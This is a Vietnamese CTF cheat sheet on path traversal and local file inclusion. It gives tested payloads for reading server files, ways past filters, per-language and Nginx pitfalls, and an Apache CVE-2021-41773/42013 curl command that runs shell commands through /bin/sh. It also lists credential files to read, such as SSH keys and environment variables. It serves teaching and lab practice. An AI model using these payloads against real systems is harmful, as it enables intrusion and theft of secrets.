# Path Traversal và LFI

Path traversal (còn gọi là directory traversal) xảy ra khi ứng dụng **ghép tên tệp bạn gửi lên vào một đường dẫn** rồi mở tệp đó mà không kiểm tra kỹ. Chỉ cần vài cụm `../` là bạn đi ngược ra khỏi thư mục được phép và đọc được tệp bất kỳ trên server: mã nguồn, tệp cấu hình chứa khoá bí mật, và tất nhiên là flag.

Khi tệp đó không chỉ được đọc mà còn được **chạy như mã** (hàm `include` của PHP), ta gọi là LFI (Local File Inclusion). LFI mở ra con đường lên RCE, chi tiết ở trang [Từ LFI lên RCE](LFI-Len-RCE.md).

![Đi ngược ra khỏi thư mục được phép bằng ../](hinh-anh/di-ra-ngoai-thu-muc.svg)

> **Môi trường đã chạy thử:** PHP 8.3 với Apache 2.4 (image `php:8.3-apache`), Python 3.12 với Flask 3.1, Node.js 22 với Express 5.3, Nginx 1.31, Apache 2.4.49 và 2.4.50, Python trên Windows 11. Mọi payload trong trang đều đã chạy, chỗ nào chưa thử sẽ ghi rõ "chưa thử".

## Mục lục

- [Hiểu nhanh lỗ hổng](#hiểu-nhanh-lỗ-hổng)
- [Dấu hiệu nhận biết](#dấu-hiệu-nhận-biết)
- [Phát hiện nhanh](#phát-hiện-nhanh)
- [Vượt bộ lọc](#vượt-bộ-lọc)
- [Theo từng ngôn ngữ](#theo-từng-ngôn-ngữ)
- [Lỗi của chính web server](#lỗi-của-chính-web-server)
- [Máy chủ Windows](#máy-chủ-windows)
- [Tệp nên đọc](#tệp-nên-đọc)
- [Khi không thấy kết quả](#khi-không-thấy-kết-quả)
- [Lấy flag](#lấy-flag)
- [Trang chi tiết](#trang-chi-tiết)
- [Luyện tập](#luyện-tập)
- [Tham khảo](#tham-khảo)

## Hiểu nhanh lỗ hổng

Một tính năng tải tài liệu viết bằng PHP:

```php
echo file_get_contents("/var/www/html/files/" . $_GET['file']);
```

Bạn gửi `file=../../../../etc/passwd`, server mở đường dẫn:

```text
/var/www/html/files/../../../../etc/passwd
```

Mỗi `../` lùi lên một thư mục, nên đường dẫn trên chính là `/etc/passwd`. Lùi quá thư mục gốc `/` thì vẫn đứng ở `/`, vì vậy **cứ thêm thật nhiều `../`** (8 đến 10 cụm), không cần đếm chính xác độ sâu.

Hàm mở tệp quyết định bạn được gì:

| Hàm | Ngôn ngữ | Bạn được gì |
|---|---|---|
| `include`, `require`, `include_once`, `require_once` | PHP | **Chạy** mã PHP có trong tệp, phần còn lại in ra nguyên văn. Đây là LFI |
| `file_get_contents`, `readfile`, `fopen`, `file`, `highlight_file` | PHP | Đọc nội dung tệp |
| `open()`, `send_file()` | Python | Đọc nội dung tệp |
| `fs.readFile()`, `res.sendFile()` | Node.js | Đọc nội dung tệp |
| `new File()`, `Files.readAllBytes()` | Java | Đọc nội dung tệp |

Với PHP, cả hai nhóm hàm đều hiểu các "wrapper" như `php://filter`, nên vẫn đọc được mã nguồn PHP kể cả khi ứng dụng chỉ dùng `file_get_contents`. Xem [Wrapper của PHP](PHP-Wrappers.md).

## Dấu hiệu nhận biết

**Tính năng hay dính:**

- Tải xuống, xem trước tệp: `download?file=bao-cao.pdf`, `view?doc=hop-dong.docx`.
- Hiện ảnh qua một trang trung gian: `image?name=avatar.png` thay vì đường dẫn ảnh trực tiếp.
- Chọn trang, chọn ngôn ngữ, chọn giao diện: `?page=about`, `?lang=vi`, `?theme=dark`. Đuôi `.php` hay được ứng dụng tự thêm vào.
- Xem log, xem tệp cấu hình trong trang quản trị.
- Tệp tĩnh do chính ứng dụng phục vụ thay vì web server: `/static/...`, `/uploads/...`, `/files/...`.

**Tên tham số đáng ngờ:** `file`, `filename`, `path`, `page`, `lang`, `template`, `view`, `doc`, `img`, `name`, `include`, `dir`, `folder`, `style`, `theme`.

**Thông báo lỗi lộ cách ghép đường dẫn:**

| Thông báo | Ý nghĩa |
|---|---|
| `Warning: include(pages/abc.php): Failed to open stream` | PHP `include`, có tiền tố `pages/` và hậu tố `.php`. Thông báo cho bạn biết luôn cách ứng dụng ghép chuỗi |
| `Warning: file_get_contents(...)` | PHP chỉ đọc tệp, không chạy |
| `FileNotFoundError: [Errno 2] No such file or directory: '/app/files/abc'` | Python, lộ luôn thư mục gốc |
| `ENOENT: no such file or directory, open '/app/files/abc'` | Node.js |
| `java.io.FileNotFoundException` | Java |

## Phát hiện nhanh

Trước tiên, gửi một tên tệp hợp lệ kèm `./` phía trước (ví dụ `file=./bao-cao.pdf`). Nếu vẫn nhận đúng tệp, ứng dụng đang ghép chuỗi vào đường dẫn thật, khả năng cao là có lỗi. Sau đó thử lần lượt:

```text
file=../../../../../../etc/passwd
file=/etc/passwd
file=....//....//....//....//....//etc/passwd
file=..%252f..%252f..%252f..%252f..%252fetc%252fpasswd
page=php://filter/convert.base64-encode/resource=index
```

**Dấu hiệu dương tính:** thấy dòng `root:x:0:0:root:/root:/bin/bash`, hoặc một chuỗi base64 dài giải mã ra mã nguồn PHP (dòng cuối chỉ chạy được với PHP).

**Nhận ra ứng dụng tự thêm đuôi:** `page=about` chạy nhưng `page=about.php` báo lỗi thì ứng dụng đang thêm `.php` vào cuối. Khi đó `/etc/passwd` sẽ thành `/etc/passwd.php` và thất bại (đã thử), hãy chuyển sang đọc mã nguồn bằng `php://filter` như dòng cuối.

## Vượt bộ lọc

| Bộ lọc | Payload | Vì sao chạy |
|---|---|---|
| Xoá `../` một lần (`str_replace`) | `....//....//....//....//etc/passwd` | Xoá cụm `../` nằm giữa `....//` thì còn lại đúng `../` |
| Như trên | `..././..././..././..././etc/passwd` | Xoá cụm `../` nằm giữa `..././` thì còn lại `../` |
| Chặn chuỗi `../` rồi mới giải mã URL thêm một lần | `%252e%252e%252f` lặp lại nhiều lần | PHP giải mã lần đầu ra `%2e%2e%2f`, bộ lọc không thấy `../`. Lần giải mã thứ hai trong mã mới biến nó thành `../` |
| Bắt buộc bắt đầu bằng thư mục cho phép | `/var/www/html/images/../../../../etc/passwd` | Bộ lọc kiểm tra `startsWith` trên chuỗi chưa chuẩn hoá |
| Chặn `../` nhưng quên đường dẫn tuyệt đối | `/etc/passwd` | Rất hay gặp với `os.path.join` của Python, xem phần bên dưới |
| Chặn chữ `php://` phân biệt hoa thường | `PhP://FilTer/convert.base64-encode/resource=index` | Tên wrapper không phân biệt hoa thường |
| Bắt buộc đuôi `.png` | `/etc/passwd%00.png` | **Chỉ PHP trước 5.3.4.** PHP 8 báo `ValueError: ... must not contain any null bytes` (đã thử), đừng tốn thời gian |
| Ứng dụng tự thêm `.php` | `php://filter/convert.base64-encode/resource=index` | Đọc `index.php` dưới dạng base64, xem [Wrapper của PHP](PHP-Wrappers.md) |

**Mã hoá URL có giúp gì không?** Trong query string, PHP, Flask, Express đều giải mã URL một lần trước khi mã ứng dụng nhìn thấy giá trị, nên với ứng dụng thì `..%2f` chẳng khác gì `../`. Mã hoá chỉ có tác dụng trong hai trường hợp: bộ lọc nằm ở lớp khác nhìn chuỗi thô (WAF, reverse proxy), hoặc ứng dụng tự giải mã thêm một lần nữa như dòng `%252e` ở bảng trên.

## Theo từng ngôn ngữ

### Python

| Đoạn mã | Payload | Kết quả |
|---|---|---|
| `os.path.join("/app/files", name)` | `/etc/passwd` | Ra `/etc/passwd`: đối số sau là đường dẫn tuyệt đối thì **bỏ hẳn** đối số trước |
| `Path("/app/files") / name` | `/etc/passwd` | Giống hệt `os.path.join` |
| `send_file(os.path.join("/app/files", name))` | `/etc/passwd` hoặc `../../etc/passwd` | Đọc được cả hai |
| `send_from_directory("/app/files", name)` | `../../etc/passwd`, `/etc/passwd` | An toàn, trả 404 |
| `werkzeug.utils.safe_join("/app/files", name)` | như trên | An toàn, trả `None` |
| `secure_filename(name)` | `../../etc/passwd` | An toàn, thành `etc_passwd` |
| `if path.startswith("/app/files"): open(path)` | `/app/files/../../etc/passwd` | Đọc được, vì kiểm tra trước khi chuẩn hoá đường dẫn |

Thấy ứng dụng Flask đọc tệp theo tham số thì **thử `/etc/passwd` trước cả `../`**, vì lỗi `os.path.join` rất phổ biến và vượt qua mọi bộ lọc chỉ chặn `..`.

### Node.js

| Đoạn mã | Payload | Kết quả |
|---|---|---|
| `path.join("/app/files", name)` | `/etc/passwd` | Ra `/app/files/etc/passwd`, **không** thoát được |
| `path.join("/app/files", name)` | `../../etc/passwd` | Thoát được, ra `/etc/passwd` |
| `path.resolve("/app/files", name)` | `/etc/passwd` | Thoát được: `resolve` gặp đường dẫn tuyệt đối thì bắt đầu lại từ đó |
| `res.sendFile(path.join("/app/files", name))` | `../../etc/passwd` | Đọc được |
| `res.sendFile(name, { root: "/app/files" })` | `../../etc/passwd` | An toàn, trả 403 |
| `express.static("/app/files")` | `../`, `..%2f`, `%2e%2e/` | An toàn với Express 5.3, trả 404 |

Ngược với Python: với Node.js hãy thử `../` trước, đường dẫn tuyệt đối chỉ ăn khi mã dùng `path.resolve`.

### Nginx: `alias` thiếu dấu `/`

Cấu hình sai rất nổi tiếng:

```nginx
location /static {
    alias /app/static/;
}
```

Nginx thay phần `/static` trong URL bằng `/app/static/`. Bạn gửi `/static../app.py`, phần còn lại là `../app.py`, ghép lại thành `/app/static/../app.py`, tức là `/app/app.py`. Kết quả thử: đọc được mã nguồn ứng dụng, kể cả viết `/static..%2fapp.py`.

- **Cách dò:** lấy một tệp tĩnh có thật, ví dụ `/static/style.css`, rồi gửi `/static../static/style.css`. Vẫn nhận được tệp thì cấu hình bị lỗi (đã thử).
- `/static/../app.py` thì **không** chạy, vì Nginx tự chuẩn hoá `/../` trước.
- Viết đúng `location /static/` (có dấu `/` ở cuối) thì không còn lỗi (đã thử).
- Chỉ lùi được **một cấp** so với thư mục alias, nên hãy nghĩ xem tệp đáng giá nằm cạnh thư mục tĩnh: `app.py`, `.env`, `config.py`, `package.json`.

### Java (chưa thử)

- Tomcat coi `;` là tham số đường dẫn, nên khi một reverse proxy chặn `/manager`, thử `/abc/..;/manager/html`: proxy không thấy `/manager`, còn Tomcat bỏ `;` và hiểu thành `/manager/html`.
- Các hệ thống Java rất cũ còn giải mã UTF-8 "quá dài", ví dụ `%c0%ae%c0%ae/` thay cho `../`.

## Lỗi của chính web server

**Apache 2.4.49 (CVE-2021-41773) và 2.4.50 (CVE-2021-42013).** Bản 2.4.49 không nhận ra `.%2e` là `..`. Bản 2.4.50 vá chưa hết, vẫn bị mã hoá hai lần `%%32%65` (`%32` là `2`, `%65` là `e`, ghép lại thành `%2e`).

| Phiên bản | Payload | Kết quả thử |
|---|---|---|
| 2.4.49 | `/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd` | Đọc được |
| 2.4.49 và 2.4.50 | `/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd` | Đọc được |
| 2.4.50 | `/cgi-bin/.%2e/.%2e/...` | Bị chặn, trả 400 |

Vài điều kiện rút ra khi thử:

- Nhớ dùng `curl --path-as-is` hoặc Burp để đường dẫn được gửi nguyên văn.
- Lỗi chỉ đọc được tệp khi thư mục gốc được cấu hình `Require all granted` (mặc định là cấm). Bài CTF dùng lỗi này hầu như luôn mở sẵn quyền đó.
- Đường dẫn phải bắt đầu bằng một thư mục được ánh xạ bằng `Alias` hoặc `ScriptAlias`, như `/cgi-bin/`. Trên Apache cài từ gói của Debian, Ubuntu còn có `/icons/` (chưa thử). Đi thẳng từ thư mục gốc của web (`/.%2e/.%2e/...`) bị trả 403.
- Khi server **bật CGI**, đọc tệp thường qua `/cgi-bin/` sẽ trả 500 vì Apache cố chạy tệp đó như một script. Gặp 500 ở đây thì mừng đi, vì bạn chạy lệnh được luôn.

Chạy lệnh khi CGI bật: gửi lệnh cho `/bin/sh` qua thân request.

```bash
curl -s --path-as-is -d 'echo Content-Type: text/plain; echo; id' 'http://TARGET/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh'
```

Kết quả thử: `uid=1(daemon) gid=1(daemon)`. Với 2.4.50 thay `.%2e` bằng `.%%32%65`. Số cụm phải đủ để lùi về `/`: từ `/usr/local/apache2/cgi-bin/` cần 4 cụm. Không chắc thì cứ thêm, thử với 7 cụm vẫn chạy.

## Máy chủ Windows

Kiểm thử bằng Python trên Windows 11:

- Dấu `\` và `/` dùng lẫn lộn được: `..\..\Windows\win.ini` và `../../Windows/win.ini` đều chạy.
- Thừa `..\` thì dừng ở gốc ổ đĩa, giống Linux.
- Đường dẫn bắt đầu bằng `\` (như `\Windows\win.ini`) được hiểu theo **ổ đĩa hiện tại**. Ứng dụng chạy ở ổ `D:` thì nó thành `D:\Windows\win.ini` và thất bại.
- `os.path.join(r"C:\app\files", name)` với `name` là `\Windows\win.ini` hoặc `C:\Windows\win.ini` đều ra `C:\Windows\win.ini`.

Tệp dùng để xác nhận lỗi: `C:\Windows\win.ini` (bắt đầu bằng `; for 16-bit app support`). Để tìm flag, thử `C:\flag.txt` rồi đến thư mục của ứng dụng.

## Tệp nên đọc

| Tệp | Có gì |
|---|---|
| `/etc/passwd` | Danh sách user, dùng để xác nhận lỗi và biết user nào có thư mục `home` |
| `/proc/self/cmdline` | Lệnh đang chạy ứng dụng, lộ đường dẫn mã nguồn như `python /app/app.py`. Các phần cách nhau bởi ký tự null |
| `/proc/self/cwd/` | Lối tắt tới thư mục làm việc của ứng dụng: `/proc/self/cwd/app.py`, `/proc/self/cwd/.env` |
| `/proc/self/environ` | Biến môi trường: `FLAG`, `SECRET_KEY`, mật khẩu cơ sở dữ liệu. Xem lưu ý bên dưới |
| `/proc/self/status` | Dòng `Uid:` cho biết tiến trình chạy bằng user nào |
| `/proc/net/tcp`, `/proc/net/fib_trie` | Các cổng đang lắng nghe (số cổng viết dạng hex) và địa chỉ IP nội bộ, hữu ích khi muốn [SSRF](../SSRF/README.md) tiếp |
| `/etc/hosts` | Tên các container khác trong cùng mạng |
| `.env`, `config.php`, `settings.py`, `config.js`, `application.properties` | Khoá bí mật, mật khẩu |
| `/etc/nginx/nginx.conf`, `/etc/nginx/sites-enabled/default`, `/etc/apache2/sites-enabled/000-default.conf` | Thư mục gốc của web, cấu hình proxy, các ứng dụng nội bộ |
| `/home/USER/.ssh/id_rsa`, `/root/.ssh/id_rsa` | Khoá SSH, dùng được nếu server mở cổng SSH |
| `/home/USER/.bash_history` | Lệnh đã gõ, đôi khi chứa mật khẩu |
| `/proc/self/cwd/Dockerfile`, `/proc/self/cwd/docker-compose.yml` | Đôi khi được chép theo mã nguồn, lộ vị trí flag và biến môi trường |

**Lưu ý với `/proc/self/environ`:** kết quả thử cho thấy Apache với mod_php trả về `Permission denied`. Tiến trình Apache khởi động bằng root rồi mới hạ quyền xuống `www-data`, và Linux khoá tệp `environ` của những tiến trình như vậy. Ứng dụng chạy bằng một user từ đầu đến cuối (Flask, Node.js, `php -S`) thì đọc bình thường.

Tệp `environ` và `cmdline` dùng ký tự null để ngăn cách, xem trong Burp ở chế độ Hex hoặc chạy `tr '\0' '\n'` cho dễ đọc.

## Khi không thấy kết quả

- **Trang chạy mã PHP thay vì hiện ra:** include `index.php` thì mã bị chạy, bạn chỉ thấy giao diện. Đọc qua `php://filter/convert.base64-encode/resource=index.php` để lấy mã nguồn dạng base64.
- **Đầu ra bị lọc:** ứng dụng từ chối trả nội dung có chữ `FLAG`. Đọc qua `php://filter/convert.base64-encode/resource=/flag.txt`, chuỗi base64 không còn chữ `FLAG` nên lọt qua (đã thử).
- **Nội dung nằm trong thẻ ảnh hoặc tệp tải về:** trình duyệt không hiện được, hãy xem phản hồi thô trong Burp hoặc bằng `curl`.
- **Chỉ biết tệp có tồn tại hay không** (200 so với 404, hoặc thông báo lỗi khác nhau): vẫn dùng được để dò vị trí mã nguồn và tên tệp, rồi tìm tính năng khác in được nội dung.
- **Không liệt kê được thư mục:** `include` hay `file_get_contents` một thư mục đều thất bại (đã thử). Tên tệp flag ngẫu nhiên thì phải lên RCE, xem [Từ LFI lên RCE](LFI-Len-RCE.md).

Có kỹ thuật đọc từng ký tự dựa vào lỗi tràn bộ nhớ của PHP (filter chain oracle) khi trang không in gì cả. Nó gửi hàng nghìn request và cố tình làm PHP cạn bộ nhớ, nên repo này không đưa vào.

## Lấy flag

1. Thử các vị trí hay gặp: `/flag`, `/flag.txt`, `/app/flag.txt`, `/home/ctf/flag.txt`, `/proc/self/cwd/flag.txt`, và biến `FLAG` trong `/proc/self/environ`.
2. Không thấy thì đọc mã nguồn trước: `/proc/self/cmdline` cho biết tệp chính, rồi đọc tệp đó qua `/proc/self/cwd/`. Mã nguồn thường chỉ thẳng flag nằm ở đâu.
3. Tên tệp flag ngẫu nhiên (ví dụ `/flag-8f3a1c.txt`) thì không đoán được, phải tìm đường lên RCE: [Từ LFI lên RCE](LFI-Len-RCE.md), rồi xem tiếp [Sau khi có RCE](../00-Phuong-Phap/06-Sau-Khi-Co-RCE.md).

## Trang chi tiết

- [Wrapper của PHP](PHP-Wrappers.md): đọc mã nguồn bằng `php://filter`, chạy mã bằng `data://`, `php://input`, `phar://`, và chuỗi filter không cần tệp nào.
- [Từ LFI lên RCE](LFI-Len-RCE.md): `pearcmd.php`, tải ảnh chứa mã lên rồi include, đầu độc session và log, tính mã PIN của Werkzeug debugger.

## Luyện tập

- [PortSwigger Web Security Academy: Path traversal](https://portswigger.net/web-security/file-path-traversal) (6 lab, mỗi lab một kiểu bộ lọc trong bảng ở trên).
- DVWA: mục File Inclusion, ba mức Low, Medium, High.
- Root-Me: "Local File Inclusion", "Local File Inclusion - Double encoding", "Local File Inclusion - Wrappers", "PHP - Filters", "Directory traversal".

## Tham khảo

- [PayloadsAllTheThings: Directory Traversal](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Directory%20Traversal)
- [PayloadsAllTheThings: File Inclusion](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion)
- [PortSwigger: Path traversal](https://portswigger.net/web-security/file-path-traversal)
- [HackTricks: File Inclusion/Path traversal](https://hacktricks.wiki/en/pentesting-web/file-inclusion/index.html)
